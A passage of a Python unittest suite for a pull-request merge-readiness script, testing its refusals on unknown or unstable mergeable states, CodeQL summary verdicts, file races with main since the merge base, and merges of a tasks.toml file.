        """Make each full evaluation take `seconds` of the fake clock; returns the times at which the evaluations started."""
        get, started = api.get, []

        def slow_get(path):
            if path == self.PULLS:
                started.append(wait.now)
                wait.now += seconds
            return get(path)

        api.get = slow_get
        return started

    def test_unknown_then_clean_merges_with_the_same_pin(self):
        for flags in self.FLAGS:
            with self.subTest(flags=flags):
                api = make_api(state="unknown")
                wait = self.script(api, None, None, self.state("clean"))
                code, text = self.go(api, wait, flags)
                self.assertEqual(code, 0, text)
                self.assertEqual(wait.sleeps, [merge_ready.UNKNOWN_POLL] * 3)
                self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_every_evaluation_is_a_full_one(self):
        api = make_api(state="unknown")
        wait = self.script(api, self.state("clean"))
        self.assertEqual(self.go(api, wait)[0], 0)
        for path in (self.PULLS, self.PULLS + "/files", f"repos/{REPO}/compare/{MB}...main", f"repos/{REPO}/commits/{SHA}/check-runs"):
            self.assertEqual(api.requested.count(path), 2, path)

    def test_the_wait_is_a_few_seconds_at_a_time_and_at_most_a_minute(self):
        self.assertTrue(1 <= merge_ready.UNKNOWN_POLL <= 10)
        self.assertLessEqual(merge_ready.UNKNOWN_SECONDS, 60)

    def test_unknown_to_the_end_refuses(self):
        for flags in self.FLAGS:
            with self.subTest(flags=flags):
                api = make_api(state="unknown")
                wait = FakeWait(api)
                code, text = self.go(api, wait, flags)
                self.assertEqual((code, api.merged, wait.now), (1, [], merge_ready.UNKNOWN_SECONDS), text)
                self.assertRegex(text, r"mergeable_state is unknown(.|\n)*timed out")

    def test_the_time_an_evaluation_takes_counts_toward_the_minute(self):
        api = make_api(state="unknown")
        wait = FakeWait(api)
        started = self.takes(api, wait, 14)  # the minute starts at 14 and ends at 74
        code, text = self.go(api, wait)
        self.assertEqual(code, 1, text)
        self.assertEqual(wait.sleeps, [5, 5, 5, 3])  # the last sleep ends with the minute
        self.assertEqual(started, [0, 19, 38, 57, 74])

    def test_no_negative_sleep_when_the_minute_ends_between_two_clock_reads(self):
        api = make_api(state="unknown")
        wait = FakeWait(api)
        end = merge_ready.UNKNOWN_SECONDS
        reads = iter([0, 0, end - 0.1, end + 0.1])
        wait.clock = lambda: next(reads, end + 1)
        code, text = self.go(api, wait)
        self.assertEqual((code, wait.sleeps, api.merged), (1, [0], []), text)

    def test_unknown_beside_any_other_reason_refuses_at_once(self):
        pending = run("static", status="in_progress", conclusion=None)
        red = run("tasks", conclusion="failure")
        cases = {
            "head moved": dict(sha=OTHER_SHA),
            "path": dict(files=[file_entry("CLAUDE.md")]),
            "base": dict(base="release"),
            "red check": dict(checks=[run("guards"), red, run("static")]),
            "red and pending": dict(checks=[run("guards"), red, pending]),
        }
        without_wait = {"pending check": dict(checks=[run("guards"), run("tasks"), pending])}  # with --wait it is waited for, see below
        for flags in self.FLAGS:
            for name, kwargs in {**cases, **({} if flags else without_wait)}.items():
                with self.subTest(name, flags=flags):
                    api = make_api(state="unknown", **kwargs)
                    wait = FakeWait(api)
                    code, text = self.go(api, wait, flags)
                    self.assertEqual((code, wait.sleeps, api.merged), (1, [], []), text)

    def test_a_pending_required_check_beside_unknown_still_waits_under_wait(self):
        api = pending_api(state="unknown")
        wait = FakeWait(api, settle=3)
        self.assertEqual(self.go(api, wait, ("--wait",))[0], 0)
        self.assertEqual(wait.sleeps, [merge_ready.WAIT_POLL] * 3)

    def test_what_changes_while_waiting_refuses(self):
        cases = {
            "head moved": (lambda d: d[self.PULLS].update(head={"sha": OTHER_SHA}), r"head is"),
            "main moved": (lambda d: d[f"repos/{REPO}/compare/{MB}...main"].update(files=[{"filename": "docs/product/flow.md"}]), r"main changed"),
            "check red": (self.checks(run("static", conclusion="failure")), r"static: failure"),
            "behind": (self.state("behind"), r"mergeable_state is behind"),
            "dirty": (self.state("dirty"), r"mergeable_state is dirty"),
            "blocked": (self.state("blocked"), r"mergeable_state is blocked"),
        }
        for flags in self.FLAGS:
            for name, (change, reason) in cases.items():
                with self.subTest(name, flags=flags):
                    api = make_api(state="unknown")

                    def clean_and_changed(data, change=change):
                        self.state("clean")(data)
                        change(data)

                    wait = self.script(api, clean_and_changed)
                    code, text = self.go(api, wait, flags)
                    self.assertEqual((code, len(wait.sleeps), api.merged), (1, 1, []), text)
                    self.assertRegex(text, reason)

    def test_unknown_after_the_wait_for_checks_is_waited_for_too(self):
        api = pending_api()

        def done(data):  # the checks end as another PR merges
            self.checks(run("static"))(data)
            self.state("unknown")(data)

        wait = self.script(api, done, self.state("clean"))
        code, text = self.go(api, wait, ("--wait",))
        self.assertEqual(code, 0, text)
        self.assertEqual(wait.sleeps, [merge_ready.WAIT_POLL, merge_ready.UNKNOWN_POLL])
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_a_later_unknown_under_wait_has_its_own_minute(self):
        api = make_api(state="unknown")

        def run_again(data):  # the state is computed, and a check is run again meanwhile
            self.state("blocked")(data)
            self.checks(run("static", status="in_progress", conclusion=None))(data)

        def done_and_unknown(data):
            self.state("unknown")(data)
            self.checks(run("static"))(data)

        wait = self.script(api, run_again, None, None, done_and_unknown, self.state("clean"))
        code, text = self.go(api, wait, ("--wait",))
        self.assertEqual(code, 0, text)
        self.assertEqual(wait.sleeps, [5, 30, 30, 30, 5])  # the second unknown is seen at 95 s, past the first minute
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_the_overall_limit_of_wait_ends_the_wait_for_unknown_too(self):
        api = pending_api()
        polls = merge_ready.WAIT_SECONDS // merge_ready.WAIT_POLL

        def done_and_unknown(data):
            self.checks(run("static"))(data)
            self.state("unknown")(data)

        wait = self.script(api, *[None] * (polls - 1), done_and_unknown)
        code, text = self.go(api, wait, ("--wait",))
        self.assertEqual((code, api.merged, wait.now), (1, [], merge_ready.WAIT_SECONDS), text)
        self.assertRegex(text, r"mergeable_state is unknown(.|\n)*timed out")


NO_ALERTS = {"title": "No new alerts in code changed by this pull request", "summary": "Code scanning results / CodeQL", "annotations_count": 0}
GAS = dict(rid=9, app=57789, slug="github-advanced-security")


def summary(output=None, **kwargs):
    """The `CodeQL` summary check run, completed neutral with `output` (no new alerts when None)."""
    return run("CodeQL", **{"conclusion": "neutral", "output": NO_ALERTS if output is None else output, **GAS, **kwargs})


def codeql_api(state="unstable", codeql=None, extra=(), statuses=(), wf_runs=None, total=None, **kwargs):
    """The owner-decided CodeQL case (#490 comment 7355439423 item 1, seen on #510), narrowed by M1-182 (owner decision 7369209055 on #520): the
    required checks green, java-kotlin skipped, the github-advanced-security `CodeQL` summary check completed neutral with no new alerts,
    and the CodeQL workflow run on the head succeeded."""
    codeql = codeql or run("CodeQL", conclusion="neutral", output=NO_ALERTS, **GAS)
    checks = [*(run(c) for c in REQUIRED), run("analyze (java-kotlin)", conclusion="skipped", rid=2, app=15368), codeql, *extra]
    api = make_api(state=state, checks=checks, **kwargs)
    wf_runs = [wf_run()] if wf_runs is None else wf_runs
    api.data[f"repos/{REPO}/commits/{SHA}/status"] = list(statuses)
    api.data[f"repos/{REPO}/actions/workflows/codeql.yml/runs?head_sha={SHA}&per_page=100"] = {
        "total_count": len(wf_runs) if total is None else total,
        "workflow_runs": wf_runs,
    }
    return api


def wf_run(status="completed", conclusion="success", rid=5, head=SHA):
    return {"id": rid, "name": "CodeQL", "path": ".github/workflows/codeql.yml", "head_sha": head, "status": status, "conclusion": conclusion}


# The real summary on every CodeQL-case head seen so far (#510, #514, #517, #519, #523, #524): completed neutral, no annotations, no verdict.
NOT_FOUND = {
    "title": "1 configuration not found",
    "annotations_count": 0,
    "summary": "**Warning**: Code scanning cannot determine the alerts introduced "
    "by this pull request, because 1 configuration present on refs/heads/main was not found (/language:java-kotlin)",
}


def alerts(n=2):
    return {"title": f"{n} new alerts including 1 high severity security vulnerability", "summary": "Code scanning results / CodeQL", "annotations_count": n}


class CodeqlUnstableTests(unittest.TestCase):
    """`unstable` merges only in the owner-decided CodeQL case (#490 comment 7355439423 item 1) and only with a CodeQL verdict without new alerts
    (M1-182, owner decision 7369209055 on #520: read from the check runs on the head, not the code-scanning API); everything else still refuses."""

    def test_the_codeql_case_merges_with_the_same_pin(self):
        for name, codeql in (
            ("neutral", run("CodeQL", conclusion="neutral", output=NO_ALERTS, **GAS)),
            ("success", run("CodeQL", conclusion="success", output=NO_ALERTS, **GAS)),
        ):
            with self.subTest(name):
                api = codeql_api(codeql=codeql)
                code, text = go(api)
                self.assertEqual(code, 0, text)
                self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_per_language_runs_without_alerts_still_merge(self):
        clean = {"title": None, "summary": None, "annotations_count": 0}
        extra = [run(f"analyze ({lang})", rid=20 + i, output=clean) for i, lang in enumerate(("actions", "python"))]
        api = codeql_api(extra=extra)
        self.assertEqual(go(api)[0], 0)
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_everything_else_refuses_as_unstable(self):
        queued = dict(status="queued", conclusion=None, rid=9)
        not_case, not_green, wf = r"no CodeQL check from", r"not green besides .*: ", r"codeql.yml run on aaaaaaa is "
        no_verdict, new_alerts, unreadable = r"CodeQL summary has no verdict yet", r"reports new alerts", r"cannot be read"
        not_positive = r"does not report 'No new alerts'.*no verdict"
        cases = {
            "other check red": (dict(extra=[run("ui", conclusion="failure", rid=3)]), not_green + "ui"),
            "other check pending": (dict(extra=[run("ui", status="in_progress", conclusion=None, rid=3)]), not_green + "ui"),
            "other check neutral": (dict(extra=[run("ui", conclusion="neutral", rid=3)]), not_green + "ui"),
            "codeql failed": (dict(codeql=run("CodeQL", conclusion="failure", output=alerts(), **GAS)), new_alerts),
            "codeql failed without output": (dict(codeql=run("CodeQL", conclusion="failure", output=NO_ALERTS, **GAS)), new_alerts),
            "codeql action required": (dict(codeql=run("CodeQL", conclusion="action_required", output=NO_ALERTS, **GAS)), new_alerts),
            "codeql queued": (dict(codeql=run("CodeQL", output=NO_ALERTS, **queued, app=57789, slug="github-advanced-security")), no_verdict),
            "codeql in progress": (dict(codeql=run("CodeQL", status="in_progress", conclusion=None, output=NO_ALERTS, **GAS)), no_verdict),
            "codeql configuration not found (real text)": (dict(codeql=summary(NOT_FOUND)), not_positive),
            "codeql configuration not found, success": (dict(codeql=summary(NOT_FOUND, conclusion="success")), not_positive),
            "codeql unknown title": (dict(codeql=summary({**NO_ALERTS, "title": "Code scanning results"})), not_positive),
            "codeql cannot determine title": (dict(codeql=summary({**NO_ALERTS, "title": "Cannot determine the alerts"})), not_positive),
            "codeql title merely mentions no new alerts": (dict(codeql=summary({**NO_ALERTS, "title": "Was there no new alerts?"})), not_positive),
            "codeql neutral with alerts": (dict(codeql=summary(alerts(1))), new_alerts),
            "codeql alerts in the title only": (dict(codeql=summary({**NO_ALERTS, "title": "3 new alerts"})), new_alerts),
            "codeql annotations only": (dict(codeql=summary({**NO_ALERTS, "annotations_count": 1})), new_alerts),
            "codeql no output": (dict(codeql={**run("CodeQL", conclusion="neutral", **GAS), "output": None}), unreadable),
            "codeql output missing": (dict(codeql={k: v for k, v in run("CodeQL", conclusion="neutral", **GAS).items() if k != "output"}), unreadable),
            "codeql empty title": (dict(codeql=summary({**NO_ALERTS, "title": ""})), unreadable),
            "codeql title not text": (dict(codeql=summary({**NO_ALERTS, "title": 3})), unreadable),
            "codeql annotations not a number": (dict(codeql=summary({**NO_ALERTS, "annotations_count": "0"})), unreadable),
            "newer codeql run failed": (dict(extra=[summary(conclusion="failure", rid=10)]), new_alerts),
            "other app": (dict(codeql=run("CodeQL", output=NO_ALERTS, app=15368, slug="github-actions")), not_case),
            "other name": (dict(codeql=run("CodeQL (java)", conclusion="neutral", output=NO_ALERTS, **GAS)), not_case),
            "analyze run with alerts": (
                dict(extra=[run("analyze (python)", rid=20, output={"annotations_count": 2})]),
                r"analyze \(python\) run has 2 annotations",
            ),
            "analyze run failed": (dict(extra=[run("analyze (actions)", conclusion="failure", rid=20)]), not_green + r"analyze \(actions\)"),
            "analyze run without output": (dict(extra=[{**run("analyze (actions)", rid=20), "output": None}]), r"analyze \(actions\).*" + unreadable),
            "analyze annotations not a number": (
                dict(extra=[run("analyze (actions)", rid=20, output={"annotations_count": None})]),
                r"analyze \(actions\).*" + unreadable,
            ),
            "commit status red": (dict(statuses=[{"context": "ext", "state": "failure"}]), not_green + "ext"),
            "commit status pending": (dict(statuses=[{"context": "ext", "state": "pending"}]), not_green + "ext"),
            "workflow failed": (dict(wf_runs=[wf_run(conclusion="failure")]), wf + "failure"),
            "workflow running": (dict(wf_runs=[wf_run(status="in_progress", conclusion=None)]), wf + "in_progress"),
            "workflow missing": (dict(wf_runs=[]), wf + "missing"),
            "workflow on another head": (dict(wf_runs=[wf_run(head=OTHER_SHA)]), wf + "missing"),
            "latest workflow run failed": (dict(wf_runs=[wf_run(rid=5), wf_run(conclusion="failure", rid=6)]), wf + "failure"),
            "workflow list truncated": (dict(total=101), r"listed 1 of 101 codeql.yml runs"),
        }
        for name, (kwargs, reason) in cases.items():
            with self.subTest(name):
                api = codeql_api(**kwargs)
                code, text = go(api)
                self.assertEqual(code, 1, text)
                self.assertRegex(text, r"mergeable_state is unstable, not clean \(.*" + reason)
                self.assertEqual(api.merged, [])

    def test_other_states_and_a_red_required_check_refuse_in_the_codeql_case(self):
        for state in ("behind", "blocked", "dirty", "unknown"):
            with self.subTest(state=state):
                api = codeql_api(state=state)
                self.assertEqual(go(api)[0], 1)
                self.assertEqual(api.merged, [])
        api = codeql_api(extra=[run("tasks", conclusion="failure", rid=4)])
        code, text = go(api)
        self.assertEqual(code, 1)
        self.assertRegex(text, r"required check tasks: failure")
        self.assertEqual(api.merged, [])

    def test_a_pending_required_check_still_waits(self):
        api = codeql_api(extra=[run("static", status="in_progress", conclusion=None, rid=4)])
        wait = FakeWait(api)
        code, text = go(api, flags=("--wait",), sleep=wait.sleep, clock=wait.clock)
        self.assertEqual(code, 1, text)
        self.assertRegex(text, r"mergeable_state is unstable(.|\n)*timed out")
        self.assertGreater(len(wait.sleeps), 1)
        self.assertEqual(api.merged, [])

    def test_a_head_without_any_codeql_run_merges_when_clean_and_never_when_unstable(self):
        """trace: M2-202. codeql.yml starts no job for a PR that changes nothing CodeQL reads: no check run, no summary, no workflow run."""
        api = make_api(checks=[run(c) for c in REQUIRED])
        code, text = go(api)
        self.assertEqual(code, 0, text)
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])
        api = make_api(state="unstable", checks=[run(c) for c in REQUIRED])
        code, text = go(api)
        self.assertEqual(code, 1, text)
        self.assertRegex(text, r"no CodeQL check from")
        self.assertEqual(api.merged, [])

    def test_a_queued_summary_refuses_at_once_even_with_wait(self):
        api = codeql_api(codeql=run("CodeQL", status="queued", conclusion=None, output=NO_ALERTS, **GAS))
        wait = FakeWait(api)
        code, text = go(api, flags=("--wait",), sleep=wait.sleep, clock=wait.clock)
        self.assertEqual(code, 1, text)
        self.assertRegex(text, r"no verdict yet")
        self.assertEqual(wait.sleeps, [], "only a pending required check is waited for; the verdict is asked for again later")
        self.assertEqual(api.merged, [])


class MergeRaceTests(unittest.TestCase):
    """M1-220 (owner decision 7562826131 item 1 on #733; the #742/#735 incident): a merge is refused when main changed, since the merge base of the
    PR head and main, a file the PR also changes. Up to date stays off (MG4): a disjoint change merges, and a PR that contains main merges."""

    PR_FILE = "docs/product/flow.md"

    def race_api(self, main_files, pr_files=None, **kwargs):
        api = make_api(files=pr_files if pr_files is not None else [file_entry(self.PR_FILE)], **kwargs)
        api.data[f"repos/{REPO}/compare/{MB}...main"] = {"files": main_files, "total_commits": 160}  # the real shape: files on the one unpaged answer
        return api

    def refused(self, api, *names, **kwargs):
        code, text = go(api, **kwargs)
        self.assertEqual(code, 1, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertRegex(text, r"main changed since this PR's base " + MB[:7])
        self.assertIn("merge main into the PR and let CI run", text)
        for name in names:
            self.assertIn(name, text)
        return text

    def test_a_disjoint_change_on_main_merges(self):
        api = self.race_api([file_entry("docs/other.md"), file_entry("scripts/ci_scope.py", status="added")])
        code, text = go(api)
        self.assertEqual(code, 0, text)
        self.assertEqual(len(api.merged), 1)

    def test_an_overlapping_change_on_main_refuses_and_names_the_files(self):
        api = self.race_api([file_entry("docs/other.md"), file_entry(self.PR_FILE), file_entry("README.md")])
        text = self.refused(api, self.PR_FILE)
        self.assertNotIn("docs/other.md", text)
        self.assertNotIn("README.md", text)

    def test_every_overlapping_file_is_named_once_sorted(self):
        a, b = "docs/milestones/a.md", "docs/milestones/b.md"
        api = self.race_api([file_entry(b), file_entry(a), file_entry(b)], pr_files=[file_entry(a), file_entry(b)])
        text = self.refused(api, f"{a}, {b}")
        self.assertEqual(text.count(b), 1)

    def test_a_pr_that_already_contains_main_merges(self):
        """The merge base is then main's tip, so nothing changed on main since it, and the merge base is what the check asks for."""
        api = make_api(files=[file_entry(self.PR_FILE)])
        api.data[f"repos/{REPO}/compare/main...{SHA}"] = {"merge_base_commit": {"sha": MAIN2}}
        api.data[f"repos/{REPO}/compare/{MAIN2}...main"] = {"files": []}
        code, text = go(api)
        self.assertEqual(code, 0, text)
        self.assertIn(f"repos/{REPO}/compare/{MAIN2}...main", api.requested)
        self.assertNotIn(f"repos/{REPO}/compare/{MB}...main", api.requested)

    def test_only_what_main_changed_after_the_merge_base_counts(self):
        """The list is main since the merge base, so an older change of the same file (already in the PR's base) is not asked about."""
        api = self.race_api([])
        self.assertEqual(go(api)[0], 0)
        self.assertIn(f"repos/{REPO}/compare/{MB}...main", api.requested)

    def test_a_delete_on_main_counts(self):
        self.refused(self.race_api([file_entry(self.PR_FILE, status="removed")]), self.PR_FILE)

    def test_a_rename_on_main_counts_for_the_old_and_the_new_name(self):
        moved = file_entry("docs/product/flow2.md", status="renamed", previous=self.PR_FILE)
        self.refused(self.race_api([moved]), self.PR_FILE)  # the PR edits the file main moved away
        self.refused(self.race_api([moved], pr_files=[file_entry("docs/product/flow2.md")]), "docs/product/flow2.md")  # the PR edits its new name

    def test_a_rename_in_the_pr_counts_for_the_old_name(self):
        pr = [file_entry("docs/product/flow2.md", status="renamed", previous=self.PR_FILE)]
        self.refused(self.race_api([file_entry(self.PR_FILE)], pr_files=pr), self.PR_FILE)

    def test_a_delete_in_the_pr_of_a_file_main_edited_refuses(self):
        self.refused(self.race_api([file_entry(self.PR_FILE)], pr_files=[file_entry(self.PR_FILE, status="removed")]), self.PR_FILE)

    def test_every_kind_is_held_to_it(self):
        for kind, files in (("general", ["docs/PLAN.md"]), ("tasks-sync", ["docs/tasks.toml"]), ("dependabot", ["gradle/wrapper/gradle-wrapper.properties"])):
            api = self.race_api([file_entry(files[0])], pr_files=[file_entry(files[0], patch=WRAP_PATCH)])
            with self.subTest(kind=kind):
                self.refused(api, files[0], kind=kind)

    def test_an_owner_batch_head_is_held_to_it(self):
        api = batch_api()
        api.data[f"repos/{REPO}/compare/{MB}...main"] = {"files": [file_entry("CLAUDE.md")]}
        code, text = go_batch(api)
        self.assertEqual(code, 1, text)
        self.assertEqual(api.merged, [])
        self.assertIn("merge main into the PR and let CI run", text)

    def test_the_refusal_is_one_reason_among_the_others(self):
        api = self.race_api([file_entry(self.PR_FILE)])
        code, text = go(api)
        self.assertEqual(code, 1, text)
        self.assertIn("merge main into the PR and let CI run", text)

    def test_a_long_list_is_shortened_but_the_count_is_kept(self):
        names = [f"docs/milestones/f{i:02}.md" for i in range(25)]
        text = self.refused(self.race_api([file_entry(n) for n in names], pr_files=[file_entry(n) for n in names]), names[0], names[19])
        self.assertIn("25 files", text)
        self.assertIn("and 5 more", text)
        self.assertNotIn(names[20], text)

    def test_waiting_is_not_for_a_race(self):
        api = self.race_api([file_entry(self.PR_FILE)])
        wait = FakeWait(api)
        code, text = go(api, flags=("--wait",), sleep=wait.sleep, clock=wait.clock)
        self.assertEqual((code, wait.sleeps, api.merged), (1, [], []), text)

    def test_unreadable_answers_refuse(self):
        for bad in (
            {},
            {"merge_base_commit": None},
            {"merge_base_commit": {}},
            {"merge_base_commit": {"sha": "main"}},
            {"merge_base_commit": {"sha": MB[:7]}},
            {"merge_base_commit": {"sha": 7}},
        ):
            api = make_api()
            api.data[f"repos/{REPO}/compare/main...{SHA}"] = bad
            with self.subTest(bad=bad):
                code, text = go(api)
                self.assertEqual((code, api.merged), (1, []), text)
                self.assertRegex(text, r"merge base .*cannot be read")

    def test_a_list_the_api_may_have_cut_off_refuses(self):
        """R1-01: the compare API lists at most 300 files (a list of exactly 300 cannot be told from a cut-off one); a race past file 300 must not merge."""
        for n in (300, 301):
            api = self.race_api([file_entry(f"x/{i}.md") for i in range(n)])
            with self.subTest(files=n):
                code, text = go(api)
                self.assertEqual((code, api.merged), (1, []), text)
                self.assertRegex(text, r"300 files.*cannot check them all")
                self.assertIn("merge main into the PR and let CI run", text)

    def test_a_list_just_under_the_cap_is_complete_and_merges_when_disjoint(self):
        api = self.race_api([file_entry(f"x/{i}.md") for i in range(299)])
        code, text = go(api)
        self.assertEqual((code, len(api.merged)), (0, 1), text)

    def test_the_files_come_from_one_unpaged_answer(self):
        """R1-02: the compare API pages over commits and puts `files` on the first page only, so a paginated read of 160 commits breaks on page 2."""
        api = self.race_api([file_entry("docs/other.md")])
        api.pages = mock.Mock(
            side_effect=lambda path, key=None: (_ for _ in ()).throw(KeyError("files")) if "/compare/" in path else FakeApi.pages(api, path, key)
        )
        code, text = go(api)
        self.assertEqual((code, len(api.merged)), (0, 1), text)
        self.assertFalse([c for c in api.pages.call_args_list if "/compare/" in c.args[0]], "the compare answer is not paginated")

    def test_an_answer_without_a_file_list_refuses_with_a_reason(self):
        for bad in ({}, {"files": None}, {"files": "x"}, {"files": {"a": 1}}, {"files": [None]}, {"files": [{"status": "added"}]}):
            api = make_api()
            api.data[f"repos/{REPO}/compare/{MB}...main"] = bad
            with self.subTest(bad=bad):
                code, text = go(api)
                self.assertEqual((code, api.merged), (1, []), text)
                self.assertRegex(text, r"file list .*cannot be read")
                self.assertNotIn("Traceback", text)

    def test_an_api_error_refuses_and_merges_nothing(self):
        api = self.race_api([])
        api.get = mock.Mock(
            side_effect=lambda path: (_ for _ in ()).throw(merge_ready.ApiError("gh api compare: boom")) if "/compare/" in path else FakeApi.get(api, path)
        )
        code, text = go(api)
        self.assertEqual((code, api.merged), (1, []), text)
        self.assertIn("boom", text)

    def test_a_moved_head_or_another_base_does_not_ask_the_compare_api(self):
        for api in (make_api(sha=OTHER_SHA), make_api(base="develop")):
            code, text = go(api)
            self.assertEqual(code, 1, text)
            self.assertFalse([p for p in api.requested if "/compare/" in p], api.requested)


TIP = "8" * 40  # the tip of main as the compare API reports it (its `base_commit`)
TASKS = "docs/tasks.toml"


class TasksTomlRaceTests(unittest.TestCase):
    """M1-241 (owner request recorded on #808): a change of docs/tasks.toml on main since the merge base does not refuse the PR when it merges cleanly
    with the PR's change and scripts/tasks.py validate passes on the merged file; every other file stays under the M1-220 race check."""

    def api(self, main_files, pr_files=None, tip=TIP):
        """An owner-batch PR whose head is the approved commit (the old record stands), editing docs/tasks.toml unless pr_files says otherwise."""
        pr_files = pr_files if pr_files is not None else [file_entry(TASKS)]
        api = batch_api(listed=f"#{N}@{SHA[:7]}", commits=[commit(SHA, [BASE0])])
        api.data[f"repos/{REPO}/pulls/{N}/files"] = pr_files
        api.data[f"repos/{REPO}/pulls/{N}"]["changed_files"] = len(pr_files)
        api.data[f"repos/{REPO}/compare/main...{SHA}"] = {"merge_base_commit": {"sha": MB}, **({"base_commit": {"sha": tip}} if tip else {})}
        api.data[f"repos/{REPO}/compare/{MB}...main"] = {"files": main_files}
        api.data[f"repos/{REPO}/compare/{MB}...{tip}"] = {"files": main_files}  # main as of its tip
        return api

    def docs_merge(self, result=(), calls=None):
        def merge(head, tip, documents):
            if calls is not None:
                calls.append((head, tip, documents))
            if isinstance(result, Exception):
                raise result
            return list(result)

        return merge

    def attempt(self, api, result=()):
        calls = []
        code, text = go_batch(api, docs_merge=self.docs_merge(result, calls))
        return code, text, calls

    def refused(self, api, *regexes, result=(), called=True):
        code, text, calls = self.attempt(api, result)
        self.assertEqual(code, 1, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertNotIn("Traceback", text)
        for regex in regexes:
            self.assertRegex(text, regex)
        self.assertEqual(bool(calls), called, calls)
        return text

    def test_a_clean_valid_tasks_toml_change_on_main_merges_with_the_old_approval(self):
        api = self.api([file_entry(TASKS)])
        code, text, calls = self.attempt(api)
        self.assertEqual((code, len(api.merged), calls), (0, 1, [(SHA, TIP, [TASKS])]), text)

    def test_a_conflicting_tasks_toml_change_refuses(self):
        self.refused(
            self.api([file_entry(TASKS)]),
            r"docs/tasks\.toml.*conflict",
            r"merge main into the PR and let CI run",
            result=["docs/tasks.toml conflicts with main's change"],
        )

    def test_a_clean_merge_that_does_not_validate_refuses(self):  # R1-01 on #802: one side moves an id, the other adds a row that depends on the old one
        text = self.refused(
            self.api([file_entry(TASKS)]),
            r"M1-9 depends on unknown task",
            r"merge main into the PR and let CI run",
            result=["merged docs/tasks.toml fails scripts/tasks.py validate: M1-9 depends on unknown task M1-8"],
        )
        self.assertIn("docs/tasks.toml", text)

    def test_another_shared_file_refuses_for_that_file_and_never_asks_about_tasks_toml(self):
        api = self.api([file_entry(TASKS), file_entry("docs/other.md")], pr_files=[file_entry(TASKS), file_entry("docs/other.md")])
        self.refused(api, r"main changed since this PR's base " + MB[:7], r"docs/other\.md", called=False)

    def test_a_rename_or_delete_of_tasks_toml_refuses(self):
        moved = file_entry("docs/tasks2.toml", status="renamed", previous=TASKS)
        for name, main_files, pr_files in (
            ("main deletes", [file_entry(TASKS, status="removed")], None),
            ("main renames away", [moved], None),
            ("main renames onto", [file_entry(TASKS, status="renamed", previous="docs/old.toml")], None),
            ("the PR deletes", [file_entry(TASKS)], [file_entry(TASKS, status="removed")]),
            ("the PR renames away", [file_entry(TASKS)], [moved]),
            ("the PR renames onto", [file_entry(TASKS)], [file_entry(TASKS, status="renamed", previous="docs/old.toml")]),
        ):
            with self.subTest(name):
                self.refused(self.api(main_files, pr_files), r"main changed since this PR's base " + MB[:7], r"docs/tasks\.toml", called=False)

    def test_an_unreadable_merge_tree_answer_refuses_with_a_reason(self):
        self.refused(
            self.api([file_entry(TASKS)]),
            r"cannot check the merge of docs/tasks\.toml with main.*unreadable output",
            result=merge_ready.MergeCheckError("git merge-tree: unreadable output"),
        )

    def test_an_unreadable_tip_of_main_refuses(self):
        for tip in (None, "main", TIP[:7], 7):
            with self.subTest(tip=tip):
                api = self.api([file_entry(TASKS)], tip=tip)
                api.data[f"repos/{REPO}/compare/main...{SHA}"]["base_commit"] = {"sha": tip}
                self.refused(api, r"tip of main cannot be read", called=False)

    def test_a_pr_without_tasks_toml_is_not_asked_about_it(self):
        api = self.api([file_entry(TASKS)], pr_files=[file_entry("docs/product/flow.md")])
        code, text, calls = self.attempt(api)
        self.assertEqual((code, calls), (0, []), text)

    def test_the_default_asks_git_for_the_merge_of_this_pr(self):  # the production wiring, as test_without_an_injected_merge_tree_git_checks_this_pr
        built = []

        class Fake:
            def __init__(self, n):
                built.append(n)

            def document_problems(self, head, tip, documents):
                return []

        api = self.api([file_entry(TASKS)])
        with mock.patch.object(merge_ready, "GitMergeTree", Fake):
            code, text = go(api, kind="owner-batch", flags=("--approval", str(CID)), merge_tree=fake_merge_tree())
        self.assertEqual((code, built), (0, [N]), text)

    def test_main_is_read_up_to_the_tip_the_merge_check_uses(self):  # a push to main between the two compare calls must not slip past
        api = self.api([file_entry("docs/other.md")])
        api.data[f"repos/{REPO}/compare/{MB}...{TIP}"] = {"files": [file_entry("docs/other.md"), file_entry("docs/product/flow.md")]}
        api.data[f"repos/{REPO}/pulls/{N}/files"] = [file_entry("docs/product/flow.md")]
        api.data[f"repos/{REPO}/pulls/{N}"]["changed_files"] = 1
        self.refused(api, r"docs/product/flow\.md", called=False)
        self.assertIn(f"repos/{REPO}/compare/{MB}...{TIP}", api.requested)

    def test_only_a_plain_edit_counts_as_one(self):
        edit = lambda **kw: [file_entry(TASKS, **kw)]  # noqa: E731  # justified: one-line test helper
        only = lambda entries: merge_ready.plain_edits(entries, [TASKS])  # noqa: E731  # justified: one-line test helper
        self.assertTrue(only(edit()) and only(edit(status="changed")))
        self.assertTrue(only([file_entry("docs/x.md")]), "an entry that does not name the file is not about it")
        for kw in (
            {"status": "added"},
            {"status": "copied", "previous": "docs/old.toml"},
            {"status": "removed"},
            {"status": "renamed", "previous": "docs/old.toml"},
        ):
            with self.subTest(kw):
                self.assertFalse(only(edit(**kw)))
        self.assertFalse(only([file_entry("docs/copy.toml", status="copied", previous=TASKS)]))
        self.assertFalse(only([{"filename": TASKS}]), "an entry without a status is unreadable")

    def test_waiting_is_not_for_a_tasks_toml_refusal(self):
        api = self.api([file_entry(TASKS)])
        wait = FakeWait(api)
        code, text = go_batch(
            api, flags=("--wait", "--approval", str(CID)), sleep=wait.sleep, clock=wait.clock, docs_merge=self.docs_merge(["docs/tasks.toml conflicts"])
        )
        self.assertEqual((code, wait.sleeps, api.merged), (1, [], []), text)


class TasksTomlMergeGitTests(unittest.TestCase):
    """M1-241 with real git and the real scripts/tasks.py: the merge of the PR head with main's tip, and validate on the merged docs/tasks.toml."""

    ENV, git, write, commit_all = MergeTreeGitTests.ENV, MergeTreeGitTests.git, MergeTreeGitTests.write, MergeTreeGitTests.commit_all

    def row(self, tid, deps=(), title="t"):
        return (
            f'[[task]]\nid = "{tid}"\ntitle = "{title}"\nmilestone = "M0"\nstatus = "todo"\nassignee = "implementer"\nrisk_class = "B"\nrisk = "normal"\n'
            f"depends_on = [{', '.join(chr(34) + d + chr(34) for d in deps)}]\n\n"
        )

